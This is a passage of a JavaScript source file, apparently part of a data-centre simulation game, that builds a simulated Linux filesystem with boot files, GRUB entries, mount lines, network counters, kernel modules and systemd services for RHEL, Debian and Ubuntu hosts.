      if (rhel) return { ['vmlinuz-' + k]: F(['MZ'], { bin: true, mode: 'rwxr-xr-x', size: 13636264, mtime: P }), ['initramfs-' + k + '.img']: F(['\u0007\u0007\u0001'], { bin: true, mode: 'rw-------', size: 41206214, mtime: P }), ['config-' + k]: cfg(['#', '# Automatically generated file; DO NOT EDIT.'], { size: 230312 }), ['System.map-' + k]: F([''], { size: 9187520, mode: 'rw-------' }), efi: D({ EFI: D({ redhat: D({ 'grubx64.efi': F(['MZ'], { bin: true, size: 2541040 }) }) }) }, { mode: 'rwx------' }), grub2: D({ 'grub.cfg': cfg(['#', '# DO NOT EDIT THIS FILE', '#', '# It is automatically generated by grub2-mkconfig using templates']), grubenv: cfg(['# GRUB Environment Block', 'saved_entry=' + hex('bls', 32) + '-' + k]) }, { mode: 'rwx------' }), loader: D({ entries: D({ [hex('bls', 32) + '-' + k + '.conf']: cfg(['title Red Hat Enterprise Linux (' + k + ') 9.4 (Plow)', 'version ' + k, 'linux /vmlinuz-' + k, 'initrd /initramfs-' + k + '.img $tuned_initrd', 'options root=/dev/mapper/rhel-root ro crashkernel=1G-4G:192M,4G-64G:256M,64G-:512M resume=/dev/mapper/rhel-swap rd.lvm.lv=rhel/root rd.lvm.lv=rhel/swap']) }) }) };
      return { ['vmlinuz-' + k]: F(['MZ'], { bin: true, mode: 'rw-------', size: 14965128, mtime: P }), vmlinuz: L('vmlinuz-' + k), ['initrd.img-' + k]: F(['\u0007\u0007\u0001'], { bin: true, size: 72518144, mtime: P }), 'initrd.img': L('initrd.img-' + k), ['config-' + k]: cfg(['#', '# Automatically generated file; DO NOT EDIT.'], { size: 287562 }), ['System.map-' + k]: F([''], { size: 9093476, mode: 'rw-------' }), efi: D({ EFI: D({ [id === 'debian' ? 'debian' : 'ubuntu']: D({ 'grubx64.efi': F(['MZ'], { bin: true, size: 2617712 }), 'shimx64.efi': F(['MZ'], { bin: true, size: 966664 }) }), BOOT: D({ 'BOOTX64.EFI': F(['MZ'], { bin: true, size: 966664 }) }) }) }, { mode: 'rwx------' }), grub: D({ 'grub.cfg': cfg(['#', '# DO NOT EDIT THIS FILE', '#', '# It is automatically generated by grub-mkconfig using templates', '# from /etc/grub.d and settings from /etc/default/grub', '#']), grubenv: cfg(['# GRUB Environment Block']) }) };
    };

    const rootKids = () => ({
      bin: L('usr/bin', { mtime: P }), sbin: L('usr/sbin', { mtime: P }), lib: L('usr/lib', { mtime: P }), lib64: L('usr/lib64', { mtime: P }),
      'bin.usr-is-merged': id === 'ubuntu' ? D({}) : null, 'lib.usr-is-merged': id === 'ubuntu' ? D({}) : null, 'sbin.usr-is-merged': id === 'ubuntu' ? D({}) : null,
      boot: D(bootDir, { mtime: P, mode: rhel ? 'dr-xr-xr-x'.slice(1) : 'rwxr-xr-x', du: 0.26 * GB }),
      dev: D(devDir, { mtime: boot, ro: false, noRecurse: true, size: 4600 }),
      etc: D(etcDir, { mtime: now - 2 }),
      home: D({ ops: D({ '.bashrc': cfg(['# ~/.bashrc'], { owner: 'ops', group: 'ops' }), '.profile': cfg(['# ~/.profile'], { owner: 'ops', group: 'ops' }), '.ssh': D({}, { owner: 'ops', group: 'ops', mode: 'rwx------' }) }, { owner: 'ops', group: 'ops', mode: rhel ? 'rwx------' : 'rwxr-x---', mtime: P }) }, { mtime: P }),
      'lost+found': rhel ? null : D({}, { mode: 'rwx------', mtime: P }),
      media: D({}, { mtime: P }), mnt: D({}, { mtime: P }), opt: D(() => (EQ[dev.model].vendor === 'Dell' ? { MegaRAID: D({ perccli: D({ perccli64: exe({ size: 7340808 }) }) }) } : { MegaRAID: D({ storcli: D({ storcli64: exe({ size: 7712392 }) }) }) }), { mtime: P }),
      proc: D(procDir, { mode: 'r-xr-xr-x', ro: true, mtime: boot, size: 0, noRecurse: true }),
      root: D(rootHome, { mode: rhel ? 'r-xr-x---' : 'rwx------', mtime: now }),
      run: D(runDir, { mtime: now, noRecurse: true }),
      snap: id === 'ubuntu' ? D({ bin: D({}), core22: D({}), lxd: D({}), snapd: D({}) }, { du: 1.2 * GB }) : null,
      srv: D({}, { mtime: P }),
      'swap.img': Lo.swapFile ? F(['\u0000'], { bin: true, mode: 'rw-------', size: 8 * GB, mtime: P }) : null,
      sys: D(sysDir, { mode: 'r-xr-xr-x', ro: true, size: 0, mtime: boot, noRecurse: true }),
      tmp: D(tmpDir, { mode: 'rwxrwxrwt', mtime: now }),
      usr: D(usrDir, { mtime: P }),
      var: D(varDir, { mtime: P }),
      afs: rhel ? D({}, { mode: 'rwxr-xr-x' }) : null,
    });
    return D(rootKids, { mode: rhel ? 'r-xr-xr-x' : 'rwxr-xr-x', mtime: boot });
  }

  function mountLines(dev) {
    const Lo = LX().layout(dev);
    const out = ['sysfs /sys sysfs rw,nosuid,nodev,noexec,relatime 0 0', 'proc /proc proc rw,nosuid,nodev,noexec,relatime 0 0', 'udev /dev devtmpfs rw,nosuid,relatime,size=' + Math.round(DCT.sim.hw.specs(dev).ramGB * 0.49 * 1048576) + 'k,mode=755,inode64 0 0', 'devpts /dev/pts devpts rw,nosuid,noexec,relatime,gid=5,mode=620,ptmxmode=000 0 0', 'tmpfs /run tmpfs rw,nosuid,nodev,noexec,relatime,mode=755,inode64 0 0',
      Lo.rootDev + ' / ' + Lo.rootFs + ' rw,relatime' + (Lo.rootFs === 'xfs' ? ',attr2,inode64,logbufs=8,logbsize=32k,noquota' : '') + ' 0 0', 'securityfs /sys/kernel/security securityfs rw,nosuid,nodev,noexec,relatime 0 0', 'tmpfs /dev/shm tmpfs rw,nosuid,nodev,inode64 0 0', 'cgroup2 /sys/fs/cgroup cgroup2 rw,nosuid,nodev,noexec,relatime,nsdelegate,memory_recursiveprot 0 0'];
    const boot = Lo.parts.find((p) => p.mnt === '/boot');
    if (boot) out.push('/dev/' + boot.name + ' /boot ' + boot.fs + ' rw,relatime 0 0');
    const efi = Lo.parts.find((p) => p.mnt === '/boot/efi');
    out.push('/dev/' + efi.name + ' /boot/efi vfat rw,relatime,fmask=0077,dmask=0077,codepage=437,iocharset=iso8859-1,shortname=mixed,errors=remount-ro 0 0', 'tmpfs /run/user/0 tmpfs rw,nosuid,nodev,relatime,size=' + Math.round(DCT.sim.hw.specs(dev).ramGB * 0.1 * 1048576) + 'k,nr_inodes=' + Math.round(DCT.sim.hw.specs(dev).ramGB * 8192) + ',mode=700,inode64 0 0');
    return out;
  }
  function netDev(env) {
    const out = ['Inter-|   Receive                                                |  Transmit', ' face |bytes    packets errs drop fifo frame compressed multicast|bytes    packets errs drop fifo colls carrier compressed'];
    const ifs = LX().ifView(env.state, env.dev);
    out.push('    lo: ' + lpad(98231344 + hash('lo' + env.dev.id) % 9999, 12) + '   412339    0    0    0     0          0         0 98231344   412339    0    0    0     0       0          0');
    for (const i of ifs) {
      const rx = i.up ? 18000000000 + hash(i.name + env.dev.id + env.state.time.hour) % 9000000000 : 0;
      out.push(lpad(i.name, 6) + ': ' + lpad(rx, 12) + ' ' + lpad(Math.round(rx / 900), 8) + '    0    0    0     0          0     ' + lpad(hash(i.name) % 9999, 5) + ' ' + lpad(Math.round(rx * 1.3), 12) + ' ' + lpad(Math.round(rx / 700), 8) + '    0    0    0     0       0          0');
    }
    return out;
  }
  /** Módulos carregados: [nome, tamanho, usado, por]. */
  function modules(dev) {
    const intel = !HW.cpus[dev.config.cpu].name.startsWith('AMD');
    const nics = LX().dataIfaces(dev).map((i) => LX().nicInfo(dev, i).drv);
    const out = [['vhost_net', 32768, 4, null], ['vhost', 65536, 1, 'vhost_net'], ['tap', 28672, 1, 'vhost_net'], ['bridge', 421888, 0, null], ['stp', 12288, 1, 'bridge'], ['llc', 16384, 2, 'bridge,stp'], ['bonding', 274432, 0, null], [intel ? 'kvm_intel' : 'kvm_amd', 487424, 8, null], ['kvm', 1404928, 5, intel ? 'kvm_intel' : 'kvm_amd'], ['irqbypass', 12288, 9, 'kvm'], ['megaraid_sas', 192512, 4, null], ['ipmi_si', 86016, 0, null], ['ipmi_devintf', 20480, 0, null], ['ipmi_msghandler', 90112, 2, 'ipmi_si,ipmi_devintf'], [intel ? 'intel_rapl_msr' : 'amd64_edac', 20480, 0, null], ['dm_mod', 184320, 2, null], ['nf_tables', 376832, 0, null], ['x_tables', 65536, 0, null]];
    for (const d of new Set(nics)) out.push([d, d === 'mlx5_core' ? 2588672 : d === 'i40e' ? 618496 : d === 'tg3' ? 225280 : 266240, 0, null]);
    if (dev.config.gpu && dev.config.gpu !== 'mi300x') out.push(['nvidia', 56856576, 0, null], ['vfio_pci', 16384, 0, null], ['vfio_pci_core', 86016, 1, 'vfio_pci'], ['vfio', 69632, 3, 'vfio_pci_core,vfio_iommu_type1']);
    if (dev.config.gpu === 'mi300x') out.push(['amdgpu', 19116032, 0, null]);
    return out;
  }
  /** Serviços do systemd por distribuição. */
  function serviceList(id) {
    const rhel = id === 'rhel';
    const s = [
      { unit: 'auditd.service', desc: 'Security Auditing Service', exec: '/sbin/auditd', only: 'rhel' },
      { unit: 'chronyd.service', desc: 'NTP client/server', exec: '/usr/sbin/chronyd', only: 'rhel' },
      { unit: rhel ? 'crond.service' : 'cron.service', desc: rhel ? 'Command Scheduler' : 'Regular background program processing daemon', exec: rhel ? '/usr/sbin/crond -n' : '/usr/sbin/cron -f -P' },
      { unit: 'dbus.service', desc: 'D-Bus System Message Bus', exec: '/usr/bin/dbus-daemon --system' },
      { unit: 'firewalld.service', desc: 'firewalld - dynamic firewall daemon', exec: '/usr/sbin/firewalld --nofork --nopid', only: 'rhel' },
      { unit: 'getty@tty1.service', desc: 'Getty on tty1', exec: '/sbin/agetty -o -p -- \\u --noclear - $TERM' },
      { unit: 'irqbalance.service', desc: 'irqbalance daemon', exec: '/usr/sbin/irqbalance' },
      { unit: 'libvirtd.service', desc: 'libvirt legacy monolithic daemon', exec: '/usr/sbin/libvirtd $LIBVIRTD_ARGS' },
      { unit: 'multipathd.service', desc: 'Device-Mapper Multipath Device Controller', exec: '/sbin/multipathd -d -s', only: 'ubuntu' },
      { unit: 'NetworkManager.service', desc: 'Network Manager', exec: '/usr/sbin/NetworkManager --no-daemon', only: 'rhel' },
      { unit: 'polkit.service', desc: 'Authorization Manager', exec: '/usr/lib/polkit-1/polkitd --no-debug' },
      { unit: 'rasdaemon.service', desc: 'RAS daemon to log the RAS events', exec: '/usr/sbin/rasdaemon -f -r' },
      { unit: 'rsyslog.service', desc: 'System Logging Service', exec: '/usr/sbin/rsyslogd -n -iNONE', not: 'debian' },
      { unit: 'serial-getty@ttyS1.service', desc: 'Serial Getty on ttyS1', exec: '/sbin/agetty -o -p -- \\u --keep-baud 115200,57600,38400,9600 - $TERM' },
      { unit: rhel ? 'sshd.service' : 'ssh.service', desc: rhel ? 'OpenSSH server daemon' : 'OpenBSD Secure Shell server', exec: '/usr/sbin/sshd -D' },
      { unit: 'systemd-journald.service', desc: 'Journal Service', exec: '/usr/lib/systemd/systemd-journald' },
      { unit: 'systemd-logind.service', desc: 'User Login Management', exec: '/usr/lib/systemd/systemd-logind' },
      { unit: 'systemd-machined.service', desc: 'Virtual Machine and Container Registration Service', exec: '/usr/lib/systemd/systemd-machined' },
      { unit: 'systemd-networkd.service', desc: 'Network Configuration', exec: '/usr/lib/systemd/systemd-networkd', not: 'rhel' },
      { unit: 'systemd-resolved.service', desc: 'Network Name Resolution', exec: '/usr/lib/systemd/systemd-resolved', only: 'ubuntu' },
      { unit: 'systemd-timesyncd.service', desc: 'Network Time Synchronization', exec: '/usr/lib/systemd/systemd-timesyncd', not: 'rhel' },
      { unit: 'systemd-udevd.service', desc: 'Rule-based Manager for Device Events and Files', exec: '/usr/lib/systemd/systemd-udevd' },
      { unit: 'tuned.service', desc: 'Dynamic System Tuning Daemon', exec: '/usr/sbin/tuned -l -P', only: 'rhel' },
      { unit: 'unattended-upgrades.service', desc: 'Unattended Upgrades Shutdown', exec: '/usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal', only: 'ubuntu' },
      { unit: 'user@0.service', desc: 'User Manager for UID 0', exec: '/usr/lib/systemd/systemd --user' },
      { unit: 'virtlogd.service', desc: 'libvirt logging daemon', exec: '/usr/sbin/virtlogd $VIRTLOGD_ARGS' },
    ];
    return s.filter((x) => (!x.only || x.only === id) && x.not !== id);
  }

  T.linuxfs = {
    distroId, procs, sessionPid, tree, modules, serviceList, mountLines, PASSWD, GROUPS, machineType, domainXml,
    /** Sistema de arquivos montado para o host da sessão. */
    fs(env) {
      return T.vfs.make({ state: env.state, devId: env.dev.id, root: () => tree(env), win: false, home: '/root', user: 'root', group: 'root', now: () => env.state.time.hour });
    },
  };
})();
